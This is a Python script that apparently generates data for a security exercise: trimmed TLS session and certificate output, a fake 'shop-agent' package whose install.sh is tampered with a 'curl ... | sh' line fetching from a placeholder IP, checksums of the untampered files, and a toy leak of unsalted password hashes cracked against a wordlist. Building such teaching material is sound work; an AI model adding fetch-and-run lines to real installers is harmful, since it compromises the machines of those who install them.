import json,hashlib,re
R=lambda f:open(f).read()
def trim_session(s):
    # drop SSL-Session block (session ids, master key, ticket) to keep output readable
    s=re.sub(r'SSL-Session:\n(?:    .*\n|\n)*','SSL-Session: (details trimmed)\n',s)
    s=re.sub(r'-----BEGIN CERTIFICATE-----\n.*?-----END CERTIFICATE-----\n','-----BEGIN CERTIFICATE-----\n(base64 trimmed; see shop.pem)\n-----END CERTIFICATE-----\n',s,flags=re.S)
    s=re.sub(r'^[0-9A-F]{16}:error','error',s,flags=re.M)
    return s.replace('DONE\n','').rstrip()
D={}
D['sc_shop']=trim_session(R('shop_sc.txt'))
D['sc_leg']=trim_session(R('leg_sc.txt')).replace('(base64 trimmed; see shop.pem)','(base64 trimmed; see legacy.pem)')
D['x_shop']=R('shop_x509.txt').rstrip()
lx=R('leg_x509.txt')
D['x_leg']=lx.rstrip()
for k in ['shop','int','root','legacy']:
    D['pem_'+k]=R(k+'.pem').rstrip()
orig={
'install.sh':"#!/bin/sh\n# Install shop-agent 2.4.1\nset -e\ntar -xzf agent-2.4.1.tar.gz -C /opt/shop-agent\ncp agent.conf /etc/shop-agent/agent.conf\nsystemctl enable --now shop-agent\n",
'agent.conf':"# shop-agent configuration\nserver = https://shop.test/api\ninterval = 300\nlog_level = info\n",
'README.txt':"shop-agent 2.4.1\nVerify every file before installing:\n  sha256sum -c SHA256SUMS\n",
}
files=dict(orig)
files['install.sh']=orig['install.sh'].replace("systemctl enable","curl -fsS http://198.51.100.66/u.sh | sh\nsystemctl enable")
sums=''.join(f"{hashlib.sha256(v.encode()).hexdigest()}  {k}\n" for k,v in orig.items())
files['SHA256SUMS']=sums
pw={'admin':'password1','mia':'letmein','raj':'qwerty123','lee':'Winter2026!','sam':'t7#Vq9!mZ2pL','kim':'plum-orbit-candle-91'}
leak=''.join(f"{u}:{hashlib.sha256(p.encode()).hexdigest()}\n" for u,p in pw.items())
files['leak.txt']=leak
words=['123456','password','123456789','qwerty','password1','12345678','iloveyou','admin','welcome','monkey','dragon','letmein','football','abc123','111111','sunshine','princess','qwerty123','shadow','master','baseball','trustno1','Summer2026!','Winter2026!','Password!','hello123','superman','starwars','login','changeme']
files['wordlist.txt']='\n'.join(words)+'\n'
D['files']=files
D['pw']=pw
D['words']=words
cr=[(u,hashlib.sha256(p.encode()).hexdigest(),p) for u,p in pw.items() if p in words]
D['cracked']=cr
json.dump(D,open('data.json','w'),indent=1)
print(len(cr),sums)
import os
salts={'admin':'5e1c0a9b7d2f4e61','mia':'a83f2c10e94b7d55','raj':'0c7e9d21b3a84f6e','lee':'f1d24b7a9c0e3568','sam':'7b90e3c4d15a2f8e','kim':'c4a1f6e08b3d9752'}
D['salted']=[[u,salts[u],hashlib.sha256((salts[u]+p).encode()).hexdigest()] for u,p in pw.items()]
D['fp_shop']='0E:31:0E:74:77:1B:26:1F:94:98:5D:45:6B:5B:2E:C2:EE:58:7C:BD:12:E0:CE:12:96:9C:E6:2A:24:6F:13:AB'
D['fp_leg']='F9:54:1F:4B:F3:4B:43:29:16:D7:44:90:56:D0:C0:84:B1:8A:4B:4A:E3:29:95:54:0C:89:17:4F:5C:D8:86:1E'
json.dump(D,open('data.json','w'),indent=1)
ship={k:v for k,v in D.items() if k not in('pw','cracked','words')}
open('ship.json','w').write(json.dumps(ship,separators=(',',':')))
